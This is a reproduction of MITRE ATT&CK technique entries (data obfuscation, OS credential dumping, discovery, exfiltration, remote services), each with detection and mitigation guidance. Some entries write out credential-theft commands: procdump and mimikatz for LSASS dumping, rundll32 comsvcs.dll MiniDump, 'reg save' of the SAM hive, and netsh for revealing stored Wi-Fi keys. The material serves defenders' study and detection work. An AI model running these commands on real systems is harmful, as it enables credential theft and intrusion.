# MITRE ATT&CK 20.1
source: https://attack.mitre.org
license: © 2026 The MITRE Corporation. This work is reproduced and distributed with the permission of The MITRE Corporation. MITRE grants a non-exclusive, royalty-free license to use ATT&CK for research, development, and commercial purposes; it is provided "as is", without warranty (full text: agent/knowledge/LICENSE-mitre-attack in the source).

## T1001: Data Obfuscation
names: t1001; data obfuscation
Tactic: command and control
Adversaries may obfuscate command and control traffic to make it more difficult to detect. Command and control (C2) communications are hidden (but not necessarily encrypted) in an attempt to make the content more difficult to discover or decipher and to make the communication less conspicuous and hide commands from being seen. This encompasses many methods, such as adding junk data to protocol traffic, using steganography, or impersonating legitimate protocols.
Detect: Identifies custom or previously unseen userland processes initiating high-volume HTTP connections with low response volume.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate some obfuscation activity at the network level.
Read more: https://attack.mitre.org/techniques/T1001

## T1001.001: Data Obfuscation: Junk Data
names: t1001.001; junk data
Tactic: command and control
Adversaries may add junk data to protocols used for command and control to make detection more difficult. By adding random or meaningless data to the protocols used for command and control, adversaries can prevent trivial methods for decoding, deciphering, or otherwise analyzing the traffic. Examples may include appending/prepending data with junk characters or writing junk characters between significant characters.
Detect: Outbound traffic with anomalous payload sizes and patterns from non-networking processes, often observed via packet inspection or connection logs.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate some obfuscation activity at the network level.
Read more: https://attack.mitre.org/techniques/T1001/001

## T1001.002: Data Obfuscation: Steganography
names: t1001.002; steganography
Tactic: command and control
Adversaries may use steganographic techniques to hide command and control traffic to make detection efforts more difficult. Steganographic techniques can be used to hide data in digital messages that are transferred between systems. This hidden information can be used for command and control of compromised systems. In some cases, the passing of files embedded using steganography, such as image or document files, can be used for command and control.
Detect: Unusual use of steganographic or media processing binaries (e.g., steghide, ffmpeg, imagemagick) followed by outbound communication to external IPs with high data output and media MIME types.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate some obfuscation activity at the network level.
Read more: https://attack.mitre.org/techniques/T1001/002

## T1001.003: Data Obfuscation: Protocol or Service Impersonation
names: t1001.003; protocol or service impersonation
Tactic: command and control
Adversaries may impersonate legitimate protocols or web service traffic to disguise command and control activity and thwart analysis efforts. By impersonating legitimate protocols or web services, adversaries can make their command and control traffic blend in with legitimate network traffic.
Adversaries may impersonate a fake SSL/TLS handshake to make it look like subsequent traffic is SSL/TLS encrypted, potentially interfering with some security tooling, or to make the traffic look like it is related with a trusted entity.
Adversaries may also leverage legitimate protocols to impersonate expected web traffic or trusted services. For example, adversaries may manipulate HTTP headers, URI endpoints, SSL certificates, and transmitted data to disguise C2 communications or mimic legitimate services such as Gmail, Google Drive, and Yahoo Messenger.
Detect: Detection of binaries spawning encrypted sessions using OpenSSL or curl to external services with mismatched ports/protocols.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate some obfuscation activity at the network level.
Read more: https://attack.mitre.org/techniques/T1001/003

## T1003: OS Credential Dumping
names: t1003; os credential dumping
Tactic: credential access
Adversaries may attempt to dump credentials to obtain account login and credential material, normally in the form of a hash or a clear text password. Credentials can be obtained from OS caches, memory, or structures. Credentials can then be used to perform Lateral Movement and access restricted information.
Several of the tools mentioned in associated sub-techniques may be used by both adversaries and professional security testers. Additional custom tools likely exist as well.
Detect: Processes opening /proc/*/mem or /proc/*/maps targeting credential-storing services like sshd or login.
Prevent:
- Encrypt Sensitive Information: Ensure Domain Controller backups are properly secured.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to secure LSASS and prevent credential stealing.
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- User Training: Limit credential overlap across accounts and systems by training users and administrators not to use the same password for multiple accounts.
Read more: https://attack.mitre.org/techniques/T1003

## T1003.001: OS Credential Dumping: LSASS Memory
names: t1003.001; lsass memory
Tactic: credential access
Adversaries may attempt to access credential material stored in the process memory of the Local Security Authority Subsystem Service (LSASS). After a user logs on, the system generates and stores a variety of credential materials in LSASS process memory. These credential materials can be harvested by an administrative user or SYSTEM and used to conduct Lateral Movement using Use Alternate Authentication Material.
As well as in-memory techniques, the LSASS process memory can be dumped from the target host and analyzed on a local system.
For example, on the target host use procdump:
* procdump -ma lsass.exe lsass_dump
Locally, mimikatz can be run using:
* sekurlsa::Minidump lsassdump.dmp
* sekurlsa::logonPasswords
Built-in Windows tools such as comsvcs.dll can also be used:
* rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump PID lsass.dmp full
Detect: A non-privileged or abnormal process attempts to open a handle with full access (0x1F0FFF) to lsass.exe and subsequently invokes memory dump, file creation, or registry modification indicative of credential scraping.
Prevent:
- Operating System Configuration: Consider disabling or restricting NTLM.
- Credential Access Protection: With Windows 10, Microsoft implemented new protections called Credential Guard to protect the LSA secrets that can be used to obtain credentials through forms of credential dumping.
- Privileged Process Integrity: On Windows 8.1 and Windows Server 2012 R2, enable Protected Process Light for LSA.
- Privileged Account Management: Do not put user or admin domain accounts in the local administrator groups across systems unless they are tightly controlled, as this is often equivalent to having a local administrator account with the same password on all systems.
Read more: https://attack.mitre.org/techniques/T1003/001

## T1003.002: OS Credential Dumping: Security Account Manager
names: t1003.002; security account manager
Tactic: credential access
Adversaries may attempt to extract credential material from the Security Account Manager (SAM) database either through in-memory techniques or through the Windows Registry where the SAM database is stored. The SAM is a database file that contains local accounts for the host, typically those found with the net user command. Enumerating the SAM database requires SYSTEM level access.
A number of tools can be used to retrieve the SAM file through in-memory techniques:
* pwdumpx.exe
* gsecdump
* Mimikatz
* secretsdump.py
Alternatively, the SAM can be extracted from the Registry with Reg:
* reg save HKLM\sam sam
* reg save HKLM\system system
Creddump7 can then be used to process the SAM database locally to retrieve hashes.
Notes:
* RID 500 account is the local, built-in administrator.
* RID 501 is the guest account.
* User accounts start with a RID of 1,000+.
Detect: An adversary running with SYSTEM-level privileges executes commands or accesses registry keys to dump the SAM hive or directly reads sensitive local files from the config directory.
Prevent:
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- Privileged Account Management: Do not put user or admin domain accounts in the local administrator groups across systems unless they are tightly controlled, as this is often equivalent to having a local administrator account with the same password on all systems.
- Operating System Configuration: Consider disabling or restricting NTLM.
- User Training: Limit credential overlap across accounts and systems by training users and administrators not to use the same password for multiple accounts.
Read more: https://attack.mitre.org/techniques/T1003/002

## T1003.003: OS Credential Dumping: NTDS
names: t1003.003
Tactic: credential access
Adversaries may attempt to access or create a copy of the Active Directory domain database in order to steal credential information, as well as obtain other information about domain members such as devices, users, and access rights. By default, the NTDS file (NTDS.dit) is located in %SystemRoot%\NTDS\Ntds.dit of a domain controller.
In addition to looking for NTDS files on active Domain Controllers, adversaries may search for backups that contain the same or similar information.
The following tools and techniques can be used to enumerate the NTDS file and the contents of the entire Active Directory hashes.
* Volume Shadow Copy
* secretsdump.py
* Using the in-built Windows tool, ntdsutil.exe
* Invoke-NinjaCopy
Detect: Detects credential dumping attempts targeting the NTDS.dit database by monitoring shadow copy creation, suspicious file access to %SystemRoot%\NTDS\ntds.dit, and the use of tooling like ntdsutil.exe or volume management APIs.
Prevent:
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- Privileged Account Management: Do not put user or admin domain accounts in the local administrator groups across systems unless they are tightly controlled, as this is often equivalent to having a local administrator account with the same password on all systems.
- User Training: Limit credential overlap across accounts and systems by training users and administrators not to use the same password for multiple accounts.
- Encrypt Sensitive Information: Ensure Domain Controller backups are properly secured.
Read more: https://attack.mitre.org/techniques/T1003/003

## T1003.004: OS Credential Dumping: LSA Secrets
names: t1003.004; lsa secrets
Tactic: credential access
Adversaries with SYSTEM access to a host may attempt to access Local Security Authority (LSA) secrets, which can contain a variety of different credential materials, such as credentials for service accounts. LSA secrets are stored in the registry at HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets. LSA secrets can also be dumped from memory.
Reg can be used to extract from the Registry. Mimikatz can be used to extract secrets from memory.
Detect: Detects adversary activity aimed at accessing LSA Secrets, including registry key export of HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets or memory scraping via tools such as Mimikatz or PowerSploit's Invoke-Mimikatz.
Prevent:
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- Privileged Account Management: Follow best practices for design and administration of an enterprise network to limit privileged account use across administrative tiers.
- User Training: Limit credential overlap across accounts and systems by training users and administrators not to use the same password for multiple accounts.
Read more: https://attack.mitre.org/techniques/T1003/004

## T1003.005: OS Credential Dumping: Cached Domain Credentials
names: t1003.005; cached domain credentials
Tactic: credential access
Adversaries may attempt to access cached domain credentials used to allow authentication to occur in the event a domain controller is unavailable.
On Windows Vista and newer, the hash format is DCC2 (Domain Cached Credentials version 2) hash, also known as MS-Cache v2 hash. The number of default cached credentials varies and can be altered per system. This hash does not allow pass-the-hash style attacks, and instead requires Password Cracking to recover the plaintext password.
Detect: Detects access to SSSD or Quest VAS cached credential databases using tdbdump or other file access patterns, requiring sudo/root access.
Prevent:
- Active Directory Configuration: Consider adding users to the "Protected Users" Active Directory security group.
- User Training: Limit credential overlap across accounts and systems by training users and administrators not to use the same password for multiple accounts.
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- Operating System Configuration: Consider limiting the number of cached credentials (HKLM\SOFTWARE\Microsoft\Windows NT\Current Version\Winlogon\cachedlogonscountvalue)
Read more: https://attack.mitre.org/techniques/T1003/005

## T1003.006: OS Credential Dumping: DCSync
names: t1003.006; dcsync
Tactic: credential access
Adversaries may attempt to access credentials and other sensitive information by abusing a Windows Domain Controller's application programming interface (API) to simulate the replication process from a remote domain controller using a technique called DCSync.
Members of the Administrators, Domain Admins, and Enterprise Admin groups or computer accounts on the domain controller are able to run DCSync to pull password data from Active Directory, which may include current and historical hashes of potentially useful accounts such as KRBTGT and Administrators. The hashes can then in turn be used to create a Golden Ticket for use in Pass the Ticket or change an account's password as noted in Account Manipulation.
DCSync functionality has been included in the "lsadump" module in Mimikatz. Lsadump also includes NetSync, which performs DCSync over a legacy replication protocol.
Detect: Detects unauthorized invocation of replication operations (DCSync) via Directory Replication Service (DRS), often executed by threat actors using Mimikatz or similar tools from non-DC endpoints.
Prevent:
- Password Policies: Ensure that local administrator accounts have complex, unique passwords across all systems on the network.
- Active Directory Configuration: Manage the access control list for "Replicating Directory Changes" and other permissions associated with domain controller replication.
- Privileged Account Management: Do not put user or admin domain accounts in the local administrator groups across systems unless they are tightly controlled, as this is often equivalent to having a local administrator account with the same password on all systems.
Read more: https://attack.mitre.org/techniques/T1003/006

## T1003.007: OS Credential Dumping: Proc Filesystem
names: t1003.007; proc filesystem
Tactic: credential access
Adversaries may gather credentials from the proc filesystem or /proc. The proc filesystem is a pseudo-filesystem used as an interface to kernel data structures for Linux based systems managing virtual memory. For each process, the /proc/<PID>/maps file shows how memory is mapped within the process’s virtual address space. And /proc/<PID>/mem, exposed for debugging purposes, provides access to the process’s virtual address space.
Detect: Monitoring adversary access to sensitive process memory via the /proc filesystem to extract credential material, often involving multi-step access to /proc/pid/mem or /proc/pid/maps combined with privilege escalation or credential scraping binaries.
Prevent:
- Password Policies: Ensure that root accounts have complex, unique passwords across all systems on the network.
- Privileged Account Management: Follow best practices in restricting access to privileged accounts to avoid hostile programs from accessing sensitive information.
Read more: https://attack.mitre.org/techniques/T1003/007

## T1003.008: OS Credential Dumping: /etc/passwd and /etc/shadow
names: t1003.008; /etc/passwd and /etc/shadow
Tactic: credential access
Adversaries may attempt to dump the contents of /etc/passwd and /etc/shadow to enable offline password cracking. Most modern Linux operating systems use a combination of /etc/passwd and /etc/shadow to store user account information, including password hashes in /etc/shadow. By default, /etc/shadow is only readable by the root user.
Linux stores user information such as user ID, group ID, home directory path, and login shell in /etc/passwd. A "user" on the system may belong to a person or a service. All password hashes are stored in /etc/shadow - including entries for users with no passwords and users with locked or disabled accounts.
Detect: Adversaries attempt to read sensitive files such as /etc/passwd and /etc/shadow for credential dumping.
Prevent:
- Privileged Account Management: Follow best practices in restricting access to privileged accounts to avoid hostile programs from accessing such sensitive information.
- Password Policies: Ensure that root accounts have complex, unique passwords across all systems on the network.
Read more: https://attack.mitre.org/techniques/T1003/008

## T1005: Data from Local System
names: t1005; data from local system
Tactic: collection
Adversaries may search local system sources, such as file systems, configuration files, local databases, virtual machine files, or process memory, to find files of interest and sensitive data prior to Exfiltration.
Adversaries may do this using a Command and Scripting Interpreter, such as cmd as well as a Network Device CLI, which have functionality to interact with the file system to gather information. Adversaries may also use Automated Collection on the local system.
Detect: Adversaries using bash scripts or tools to recursively enumerate user home directories, config files, or SSH keys.
Prevent:
- Data Loss Prevention: Data loss prevention can restrict access to sensitive data and detect sensitive data that is unencrypted.
Read more: https://attack.mitre.org/techniques/T1005

## T1006: Direct Volume Access
names: t1006; direct volume access
Tactic: stealth
Adversaries may directly access a volume to bypass file access controls and file system monitoring. Windows allows programs to have direct access to logical volumes. Programs with direct access may read and write files directly from the drive by analyzing file system data structures. This technique may bypass Windows file access controls as well as file system monitoring tools.
Utilities, such as NinjaCopy, exist to perform these actions in PowerShell. Adversaries may also use built-in or third-party utilities (such as vssadmin, wbadmin, and esentutl) to create shadow copies or backups of data from system volumes.
Detect: Processes accessing raw logical drives (e.g., \.\C:) to bypass file system protections or directly manipulate data structures.
Prevent:
- Behavior Prevention on Endpoint: Some endpoint security solutions can be configured to block some types of behaviors related to efforts by an adversary to create backups, such as command execution or preventing API calls to backup related services.
- User Account Management: Ensure only accounts required to configure and manage backups have the privileges to do so.
Read more: https://attack.mitre.org/techniques/T1006

## T1007: System Service Discovery
names: t1007; system service discovery
Tactic: discovery
Adversaries may try to gather information about registered local system services. Adversaries may obtain information about services using tools as well as OS utility commands such as sc query, tasklist /svc, systemctl --type=service, and net start. Adversaries may also gather information about schedule tasks via commands such as schtasks on Windows or crontab -l on Linux and macOS.
Adversaries may use the information from System Service Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Detect: Execution of service management commands like systemctl list-units, service --status-all, or direct reading of /etc/init.d.
Read more: https://attack.mitre.org/techniques/T1007

## T1008: Fallback Channels
names: t1008; fallback channels
Tactic: command and control
Adversaries may use fallback or alternate communication channels if the primary channel is compromised or inaccessible in order to maintain reliable command and control and to avoid data transfer thresholds.
Detect: Creation of outbound connections on alternate ports or using covert transport (e.g., ICMP, DNS) from non-network-intensive processes, following known disruption or blocked traffic.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1008

## T1010: Application Window Discovery
names: t1010; application window discovery
Tactic: discovery
Adversaries may attempt to get a listing of open application windows. Window listings could convey information about how the system is used. For example, information about application windows could be used to identify potential data to collect as well as identifying security tooling (Security Software Discovery) to evade.
Adversaries typically abuse system features for this type of enumeration. For example, they may gather information through native system features such as Command and Scripting Interpreter commands and Native API functions.
Detect: Scripted or binary usage of X11 utilities (e.g., xdotool, wmctrl) or direct /proc/*/window mappings to discover open GUI windows and active desktops.
Read more: https://attack.mitre.org/techniques/T1010

## T1011: Exfiltration Over Other Network Medium
names: t1011; exfiltration over other network medium
Tactic: exfiltration
Adversaries may attempt to exfiltrate data over a different network medium than the command and control channel. If the command and control network is a wired Internet connection, the exfiltration may occur, for example, over a WiFi connection, modem, cellular data connection, Bluetooth, or another radio frequency (RF) channel.
Adversaries may choose to do this if they have sufficient access or proximity, and the connection might not be secured or defended as well as the primary Internet-connected channel because it is not routed through the same enterprise network.
Detect: Use of rfkill, nmcli, or low-level tools (e.g., iw, hcitool, pppd) to enable alternate interfaces followed by data transfer via non-primary NICs.
Prevent:
- Disable or Remove Feature or Program: Disable WiFi connection, modem, cellular data connection, Bluetooth, or another radio frequency (RF) channel in local computer security settings or by group policy if it is not needed within an environment.
- Operating System Configuration: Prevent the creation of new network adapters where possible.
Read more: https://attack.mitre.org/techniques/T1011

## T1011.001: Exfiltration Over Other Network Medium: Exfiltration Over Bluetooth
names: t1011.001; exfiltration over bluetooth
Tactic: exfiltration
Adversaries may attempt to exfiltrate data over Bluetooth rather than the command and control channel. If the command and control network is a wired Internet connection, an adversary may opt to exfiltrate data using a Bluetooth communication channel.
Adversaries may choose to do this if they have sufficient access and proximity. Bluetooth connections might not be secured or defended as well as the primary Internet-connected channel because it is not routed through the same enterprise network.
Detect: Use of hcitool, bluetoothctl, or rfcomm to initialize Bluetooth connection paired with recent file reads by the same user or session.
Prevent:
- Disable or Remove Feature or Program: Disable Bluetooth in local computer security settings or by group policy if it is not needed within an environment.
- Operating System Configuration: Prevent the creation of new network adapters where possible.
Read more: https://attack.mitre.org/techniques/T1011/001

## T1012: Query Registry
names: t1012; query registry
Tactic: discovery
Adversaries may interact with the Windows Registry to gather information about the system, configuration, and installed software.
The Registry contains a significant amount of information about the operating system, configuration, software, and security. Information can easily be queried using the Reg utility, though other means to access the Registry exist. Some of the information may help adversaries to further their operation within a network. Adversaries may use the information from Query Registry during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions.
Detect: Registry read access associated with suspicious or non-interactive processes querying system config, installed software, or security settings.
Read more: https://attack.mitre.org/techniques/T1012

## T1014: Rootkit
names: t1014; rootkit
Tactic: stealth
Adversaries may use rootkits to hide the presence of programs, files, network connections, services, drivers, and other system components. Rootkits are programs that hide the existence of malware by intercepting/hooking and modifying operating system API calls that supply system information.
Rootkits or rootkit enabling functionality may reside at the user or kernel level in the operating system or lower, to include a hypervisor or System Firmware. Rootkits have been seen for Windows, Linux, and Mac OS X systems.
Rootkits that reside or modify boot sectors are known as Bootkits and specifically target the boot process of the operating system.
Detect: Abnormal loading of kernel modules, direct tampering with /dev, /proc, or LD_PRELOAD behaviors hiding processes or files.
Read more: https://attack.mitre.org/techniques/T1014

## T1016: System Network Configuration Discovery
names: t1016; system network configuration discovery
Tactic: discovery
Adversaries may look for details about the network configuration and settings, such as IP and/or MAC addresses, of systems they access or through information discovery of remote systems. Several operating system administration utilities exist that can be used to gather this information. Examples include Arp, ipconfig/ifconfig, nbtstat, and route.
Adversaries may also leverage a Network Device CLI on network devices to gather information about configurations and settings, such as IP addresses of configured interfaces and static/dynamic routes (e.g. show ip route, show ip interface). On ESXi, adversaries may leverage esxcli to gather network configuration information. For example, the command esxcli network nic list will retrieve the MAC address, while esxcli network ip interface ipv4 get will retrieve the local IPv4 address.
Detect: Execution of ifconfig, ip a, or access to /proc/net/ indicating collection of local interface and route configuration.
Read more: https://attack.mitre.org/techniques/T1016

## T1016.001: System Network Configuration Discovery: Internet Connection Discovery
names: t1016.001; internet connection discovery
Tactic: discovery
Adversaries may check for Internet connectivity on compromised systems. This may be performed during automated discovery and can be accomplished in numerous ways such as using Ping, tracert, and GET requests to websites, or performing initial speed testing to confirm bandwidth.
Adversaries may use the results and responses from these requests to determine if the system is capable of communicating with their C2 servers before attempting to connect to them. The results may also be used to identify routes, redirectors, and proxy servers.
Detect: Execution of ping, traceroute, or curl/wget against public IPs/domains to verify Internet reachability.
Read more: https://attack.mitre.org/techniques/T1016/001

## T1016.002: System Network Configuration Discovery: Wi-Fi Discovery
names: t1016.002; wi-fi discovery
Tactic: discovery
Adversaries may search for information about Wi-Fi networks, such as network names and passwords, on compromised systems. Adversaries may use Wi-Fi information as part of Account Discovery, Remote System Discovery, and other discovery or Credential Access activity to support both ongoing and future campaigns.
Adversaries may collect various types of information about Wi-Fi networks from hosts. For example, on Windows names and passwords of all Wi-Fi networks a device has previously connected to may be available through netsh wlan show profiles to enumerate Wi-Fi names and then netsh wlan show profile “Wi-Fi name” key=clear to show a Wi-Fi network’s corresponding password. Additionally, names and other details of locally reachable Wi-Fi networks can be discovered using calls to wlanAPI.dll Native API functions.
Detect: File access to NetworkManager connection configs and attempts to read PSK credentials from /etc/NetworkManager/system-connections/*.
Read more: https://attack.mitre.org/techniques/T1016/002

## T1018: Remote System Discovery
names: t1018; remote system discovery
Tactic: discovery
Adversaries may attempt to get a listing of other systems by IP address, hostname, or other logical identifier on a network that may be used for Lateral Movement from the current system. Functionality could exist within remote access tools to enable this, but utilities available on the operating system could also be used such as Ping, net view using Net, or, on ESXi servers, esxcli network diag ping.
Adversaries may also analyze data from local host files (ex: C:\Windows\System32\Drivers\etc\hosts or /etc/hosts) or other passive means (such as local Arp cache entries) in order to discover the presence of remote systems in an environment.
Adversaries may also target discovery of network infrastructure as well as leverage Network Device CLI commands on network devices to gather detailed information about systems within a network (e.g. show cdp neighbors, show arp).
Detect: Use of bash scripts or interactive shells to issue sequential ping, arp, or traceroute commands to map remote hosts.
Read more: https://attack.mitre.org/techniques/T1018

## T1020: Automated Exfiltration
names: t1020; automated exfiltration
Tactic: exfiltration
Adversaries may exfiltrate data, such as sensitive documents, through the use of automated processing after being gathered during Collection.
When automated exfiltration is used, other exfiltration techniques likely apply as well to transfer the information out of the network, such as Exfiltration Over C2 Channel and Exfiltration Over Alternative Protocol.
Detect: Background scripts (e.g., via cron) or daemons transmitting data repeatedly to remote IPs or URLs.
Read more: https://attack.mitre.org/techniques/T1020

## T1020.001: Automated Exfiltration: Traffic Duplication
names: t1020.001; traffic duplication
Tactic: exfiltration
Adversaries may leverage traffic mirroring in order to automate data exfiltration over compromised infrastructure. Traffic mirroring is a native feature for some devices, often used for network analysis. For example, devices may be configured to forward network traffic to one or more destinations for analysis by a network analyzer or other monitoring device.
Adversaries may abuse traffic mirroring to mirror or redirect network traffic through other infrastructure they control. Malicious modifications to network devices to enable traffic redirection may be possible through ROMMONkit or Patch System Image.
Many cloud-based environments also support traffic mirroring. For example, AWS Traffic Mirroring, GCP Packet Mirroring, and Azure vTap allow users to define specified instances to collect traffic from and specified targets to send collected traffic to.
Detect: Configuration changes to virtual TAP/mirror policies that forward traffic to unapproved destinations.
Prevent:
- Encrypt Sensitive Information: Ensure that all wired and/or wireless traffic is encrypted appropriately.
- User Account Management: In cloud environments, ensure that users are not granted permissions to create or modify traffic mirrors unless this is explicitly required.
- Data Loss Prevention: Implement Data Loss Prevention (DLP) solutions to monitor, detect, and control the flow of sensitive information.
Read more: https://attack.mitre.org/techniques/T1020/001

## T1021: Remote Services
names: t1021; remote services
Tactic: lateral movement
Adversaries may use Valid Accounts to log into a service that accepts remote connections, such as telnet, SSH, and VNC. The adversary may then perform actions as the logged-on user.
In an enterprise environment, servers and workstations can be organized into domains. Domains provide centralized identity management, allowing users to log in using one set of credentials across the entire network. If an adversary is able to obtain a set of valid domain credentials, they could log in to many different machines using remote access protocols such as secure shell (SSH) or remote desktop protocol (RDP). They could also log in to accessible SaaS or IaaS services, such as those that federate their identities to the domain, or management platforms for internal virtualization environments such as VMware vCenter.
Detect: SSH session from new source IP followed by interactive shell or privilege escalation (e.g., sudo, su) and outbound lateral connection.
Prevent:
- Limit Access to Resource Over Network: Prevent unnecessary remote access to file shares, hypervisors, sensitive systems, etc.
- Audit: Perform audits or scans of systems, permissions, insecure software, insecure configurations, etc. to identify potential weaknesses.
- User Account Management: Limit the accounts that may use remote services.
- Disable or Remove Feature or Program: If remote services, such as the ability to make direct connections to cloud virtual machines, are not required, disable these connection types where feasible.
Read more: https://attack.mitre.org/techniques/T1021

## T1021.001: Remote Services: Remote Desktop Protocol
names: t1021.001; remote desktop protocol
Tactic: lateral movement
Adversaries may use Valid Accounts to log into a computer using the Remote Desktop Protocol (RDP). The adversary may then perform actions as the logged-on user.
Remote desktop is a common feature in operating systems. It allows a user to log into an interactive session with a system desktop graphical user interface on a remote system. Microsoft refers to its implementation of the Remote Desktop Protocol (RDP) as Remote Desktop Services (RDS).
Adversaries may connect to a remote system over RDP/RDS to expand access if the service is enabled and allows access to accounts with known credentials. Adversaries will likely use Credential Access techniques to acquire credentials to use with RDP. Adversaries may also use RDP in conjunction with the Accessibility Features or Terminal Services DLL for Persistence.
Detect: Remote Desktop (RDP) logon by a user followed by unusual process execution, file access, or lateral movement activity within a short timeframe.
Prevent:
- Audit: Audit the Remote Desktop Users group membership regularly.
- Limit Access to Resource Over Network: Use remote desktop gateways.
- Network Segmentation: Do not leave RDP accessible from the internet.
- Operating System Configuration: Change GPOs to define shorter timeouts sessions and maximum amount of time any single session can be active.
Read more: https://attack.mitre.org/techniques/T1021/001

## T1021.002: Remote Services: SMB/Windows Admin Shares
names: t1021.002; smb/windows admin shares
Tactic: lateral movement
Adversaries may use Valid Accounts to interact with a remote network share using Server Message Block (SMB). The adversary may then perform actions as the logged-on user.
SMB is a file, printer, and serial port sharing protocol for Windows machines on the same network or domain. Adversaries may use SMB to interact with file shares, allowing them to move laterally throughout a network. Linux and macOS implementations of SMB typically use Samba.
Detect: An SMB-based remote file share access followed by lateral movement actions such as remote service creation, task scheduling, or suspicious process execution on the target host using ADMIN$ or C$ shares.
Prevent:
- Privileged Account Management: Deny remote use of local admin credentials to log into systems.
- Limit Access to Resource Over Network: Consider disabling Windows administrative shares.
- Filter Network Traffic: Consider using the host firewall to restrict file sharing communications such as SMB.
- Password Policies: Do not reuse local administrator account passwords across systems.
Read more: https://attack.mitre.org/techniques/T1021/002

## T1021.003: Remote Services: Distributed Component Object Model
names: t1021.003; distributed component object model
Tactic: lateral movement
Adversaries may use Valid Accounts to interact with remote machines by taking advantage of Distributed Component Object Model (DCOM). The adversary may then perform actions as the logged-on user.
The Windows Component Object Model (COM) is a component of the native Windows application programming interface (API) that enables interaction between software objects, or executable code that implements one or more interfaces. Through COM, a client object can call methods of server objects, which are typically Dynamic Link Libraries (DLL) or executables (EXE). Distributed COM (DCOM) is transparent middleware that extends the functionality of COM beyond a local computer using remote procedure call (RPC) technology.
Detect: A remote DCOM invocation by a privileged account using RPC (port 135), followed by abnormal process instantiation or module loading on the remote system indicative of code execution.
Prevent:
- Disable or Remove Feature or Program: Consider disabling DCOM through Dcomcnfg.exe.
- Application Isolation and Sandboxing: Ensure all COM alerts and Protected View are enabled.
- Network Segmentation: Enable Windows firewall, which prevents DCOM instantiation by default.
- Privileged Account Management: Modify Registry settings (directly or using Dcomcnfg.exe) in HKEY_LOCAL_MACHINE\SOFTWARE\Classes\AppID\{{AppID_GUID}} associated with the process-wide security of individual COM applications.
Read more: https://attack.mitre.org/techniques/T1021/003

## T1021.004: Remote Services: SSH
names: t1021.004
Tactic: lateral movement
Adversaries may use Valid Accounts to log into remote machines using Secure Shell (SSH). The adversary may then perform actions as the logged-on user.
SSH is a protocol that allows authorized users to open remote shells on other computers. Many Linux and macOS versions come with SSH installed by default, although typically disabled until the user enables it. On ESXi, SSH can be enabled either directly on the host (e.g., via vim-cmd hostsvc/enable_ssh) or via vCenter. Modern versions of Windows include a built-in SSH server and client. The SSH server can be configured to use standard password authentication or public-private keypairs in lieu of or in addition to a password. In this authentication scenario, the user’s public key must be in a special file on the computer running the server that lists which keypairs are allowed to log in as that user (i.e., SSH Authorized Keys).
Detect: SSH login from a remote system (via sshd), followed by user context execution of suspicious binaries or privilege escalation behavior.
Prevent:
- Disable or Remove Feature or Program: Disable the SSH daemon on systems that do not require it, especially ESXi servers.
- Multi-factor Authentication: Require multi-factor authentication for SSH connections wherever possible, such as password protected SSH keys.
- User Account Management: Limit which user accounts are allowed to login via SSH.
Read more: https://attack.mitre.org/techniques/T1021/004

## T1021.005: Remote Services: VNC
names: t1021.005
Tactic: lateral movement
Adversaries may use Valid Accounts to remotely control machines using Virtual Network Computing (VNC). VNC is a platform-independent desktop sharing system that uses the RFB (“remote framebuffer”) protocol to enable users to remotely control another computer’s display by relaying the screen, mouse, and keyboard inputs over the network.
VNC differs from Remote Desktop Protocol as VNC is screen-sharing software rather than resource-sharing software. By default, VNC uses the system's authentication, but it can be configured to use credentials specific to VNC.
Detect: Spawning of VNC-related processes (e.g., x11vnc, vncserver) coupled with authentication logs and port listening behavior on TCP 5900.
Prevent:
- Disable or Remove Feature or Program: Uninstall any VNC server software where not required.
- Filter Network Traffic: VNC defaults to TCP ports 5900 for the server, 5800 for browser access, and 5500 for a viewer in listening mode.
- Audit: Inventory workstations for unauthorized VNC server software.
- Limit Software Installation: Restrict software installation to user groups that require it.
Read more: https://attack.mitre.org/techniques/T1021/005

## T1021.006: Remote Services: Windows Remote Management
names: t1021.006; windows remote management
Tactic: lateral movement
Adversaries may use Valid Accounts to interact with remote systems using Windows Remote Management (WinRM). The adversary may then perform actions as the logged-on user.
WinRM is the name of both a Windows service and a protocol that allows a user to interact with a remote system (e.g., run an executable, modify the Registry, modify services). It may be called with the winrm command or by any number of programs such as PowerShell. WinRM can be used as a method of remotely interacting with Windows Management Instrumentation.
Detect: Adversaries using WinRM to remotely execute commands, launch child processes, or access WMI.
Prevent:
- Disable or Remove Feature or Program: Disable the WinRM service.
- Privileged Account Management: If the service is necessary, lock down critical enclaves with separate WinRM accounts and permissions.
- Network Segmentation: If the service is necessary, lock down critical enclaves with separate WinRM infrastructure and follow WinRM best practices on use of host firewalls to restrict WinRM access to allow communication only to/from specific devices.
Read more: https://attack.mitre.org/techniques/T1021/006

## T1021.007: Remote Services: Cloud Services
names: t1021.007; cloud services
Tactic: lateral movement
Adversaries may log into accessible cloud services within a compromised environment using Valid Accounts that are synchronized with or federated to on-premises user identities. The adversary may then perform management actions or access cloud-hosted resources as the logged-on user.
